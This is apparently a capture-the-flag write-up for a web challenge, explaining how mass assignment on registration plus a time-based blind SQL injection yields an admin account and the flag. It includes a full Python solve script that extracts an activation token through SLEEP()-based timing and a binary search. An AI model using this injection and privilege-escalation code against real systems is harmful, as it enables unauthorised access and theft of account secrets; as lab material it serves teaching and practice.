# Paper Trail

Web, 250 points

## Challenge

Vantage Markets is a small paper-trading demo -- sign up, buy and sell. Everything you can do in the UI, you can also do with a slightly different request.

Somewhere past the login wall is a settings page that isn't meant for people like you.

There is no handout, only the live target.

## Analysis

The pages are `/` (login and register), `/dashboard.html` and `/settings.html`. For an admin, the settings page shows a "deployment key" fetched from `/api/admin/flag`. That key is the flag.

Two bugs combine to reach it:

1. Mass assignment. `/api/register` accepts a `role` field the form never sends, so anyone can register as `admin`. The account is created inactive, though, and login answers `account not active`.
2. Blind SQL injection. `/api/activation-probe` takes `username` and `probe`, and evaluates `probe` as a raw MySQL condition. The reply is always `{"status":"ok"}`, but `SLEEP()` works, so response time leaks one bit per request.

The inactive account needs its `activation_token`, a column in the `users` table that the injection can read.

## Solution

1. Register with `"role": "admin"`. Login now returns 403 because the account is pending.
2. Read the activation token. It is 32 hex characters. For each position, run a binary search over the 16 digits with `LOCATE()`, then confirm the digit with an equality test.
3. Send the token to `/api/activate`, log in again and request `/api/admin/flag`.

Network jitter can only make a reply slower. One fast reply therefore proves a condition false, while a true condition needs two slow replies in a row. Requests have to be sent one at a time, because parallel requests blur the timing.

```python
import sys
import time

import requests
import urllib3

urllib3.disable_warnings()

BASE = "https://<TARGET>:8446"
USER = sys.argv[1]
PASSWORD = sys.argv[2]
DELAY = 1.2
MARGIN = 0.02  # a true reply can never be faster than DELAY
TOKEN_LEN = 32
HEX = "0123456789abcdef"

S = requests.Session()
S.verify = False
def call(method, path, body=None):
    """Send a request, retrying while the backend is down. Returns (response, seconds)."""
    while True:
        try:
            start = time.time()
            r = S.request(method, BASE + path, json=body, timeout=15)
            if r.status_code not in (502, 503, 504):
                return r, time.time() - start
        except requests.RequestException:
            pass
        time.sleep(1)


def true(cond):
    """Jitter only adds time, so one fast reply proves false; true needs two slow replies."""
    for _ in range(2):
        r, t = call("POST", "/api/activation-probe",
                    {"username": USER, "probe": f"IF(({cond}),SLEEP({DELAY}),0)=0"})
        if r.status_code != 200:
            sys.exit(f"probe failed: {r.status_code} {r.text[:200]}")
        if t < DELAY + MARGIN:
            return False
    return True
def read_token():
    token = ""
    if not true("1=1") or true("1=0"):
        sys.exit("timing oracle is not working (is the account pending?)")
    while len(token) < TOKEN_LEN:
        c = f"SUBSTRING(activation_token,{len(token) + 1},1)"
        lo, hi = 0, 15
        while lo < hi:
            mid = (lo + hi) // 2
            if true(f"LOCATE({c},'{HEX}')>{mid + 1}"):
                lo = mid + 1
            else:
                hi = mid
        if true(f"{c}='{HEX[lo]}'"):
            token += HEX[lo]
            print(f"[+] {len(token):2}/{TOKEN_LEN} {token}", flush=True)
    if not true(f"activation_token='{token}'"):
        sys.exit("token failed the final check, run again")
    return token


def login():
    return call("POST", "/api/login", {"username": USER, "password": PASSWORD})[0]


r = login()
if r.status_code == 401:
    r, _ = call("POST", "/api/register", {"username": USER, "email": f"{USER}@example.test",
                                          "password": PASSWORD, "role": "admin"})
    print("[*] register:", r.status_code, r.text, flush=True)
    r = login()
print("[*] login:", r.status_code, r.text, flush=True)

if r.status_code == 403:
    token = read_token()
    r, _ = call("POST", "/api/activate", {"username": USER, "token": token})
    print("[*] activate:", r.status_code, r.text, flush=True)
    r = login()
    print("[*] login:", r.status_code, r.text, flush=True)

if not r.ok:
    sys.exit("login failed")
print("[*] me:", call("GET", "/api/me")[0].text, flush=True)
print("[*] flag:", call("GET", "/api/admin/flag")[0].text, flush=True)
```

Run it as `python solve.py <USERNAME> <PASSWORD>` with a new username.

Two shortcuts did not work. Encoding a whole character in the length of one delay needs fewer requests, but jitter makes it unreliable. Adding `status` and `isAdmin` to the registration body did not activate the account.

## Flag

The script prints the flag in its last line. The value was not recorded, so it is not included here.
